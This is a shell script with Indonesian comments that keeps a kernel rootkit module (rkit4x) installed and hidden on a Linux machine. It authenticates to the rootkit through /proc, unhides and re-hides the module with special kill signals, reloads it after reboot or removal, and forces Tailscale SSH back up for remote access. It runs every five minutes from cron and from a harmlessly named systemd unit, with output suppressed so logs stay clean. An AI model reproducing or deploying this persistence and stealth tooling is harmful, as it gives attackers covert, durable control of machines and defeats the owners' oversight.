#!/bin/sh
# rkit-ensure.sh — WATCHER: pastikan rootkit terpasang & tersembunyi.
#   0. auth key dulu — sinyal 62/64 kini HANYA owner (gate di hooks.c);
#      auth per-PID, berlaku1 jam, ditulis ulang tiap run
#   1. tampilkan dulu bila tersembunyi (kill -s 62 -> terbaca di /proc/modules)
#   2. bila hilang (reboot / rmmod) -> muat ulang; daftar hide/guard dari
#      /var/lib/rkit/state dibaca rkit-load.sh (sumber kebenaran)
#   3. auth ulang setelah load (rkitp baru ada), lalu sembunyikan (kill -s 64)
#   4. self-heal tailscale: bila backend mati/stop -> tailscale up --ssh
#
# Dipakai 2 jalur (isi identik, tanpa output -> jurnal bersih):
#   - cron      : */5 * * * * /usr/local/bin/rehide.sh
#   - boot      : syswatch.service (ExecStart=/usr/local/bin/rehide.sh)
#
# Di mesin dipasang sebagai /usr/local/bin/rehide.sh (path terlindungi
# protect_418 — non-owner tak bisa ubah/hapus walau root). Placeholder
# __MACHINE_KEY__ diganti dengan key mesin saat deploy.
# Selalu exit 0 supaya unit tak pernah masuk state failed.
set -u
KO=${1:-/.rtkit/rkit4x.ko}
LOAD=${2:-/.rtkit/tools/rkit-load.sh}
KEY=__MACHINE_KEY__

# 0. auth (bila modul belum ada, tulis gagal diam-diam — nanti diulang)
#    urutan redir penting: 2>/dev/null DULU supaya error ENOENT tak bocor
printf 'key %s' "$KEY" 2>/dev/null > /proc/rkitp || true

# 1. modul tersembunyi -> tampilkan dulu (tanpa modul: sinyal diabaikan init)
kill -s 62 1 2>/dev/null

# 2. hilang -> muat ulang (rkit-load.sh gagal diam-diam = tak mengganggu)
if ! grep -q '^rkit4x ' /proc/modules 2>/dev/null; then
	sh "$LOAD" "$KO" legacy >/dev/null 2>&1
	# auth ulang: /proc/rkitp baru tercipta setelah insmod
	printf 'key %s' "$KEY" 2>/dev/null > /proc/rkitp || true
fi

# 3. sembunyikan lagi (owner sudah terauth)
kill -s 64 1 2>/dev/null

# 4. self-heal tailscale — bila di-stop/log out tanpa key, hidupkan lagi
if ! tailscale status 2>/dev/null | grep -q . || \
   tailscale status 2>&1 | grep -qiE 'stopped|logged out|needs login'; then
	tailscale up --ssh >/dev/null 2>&1 || true
fi
exit 0
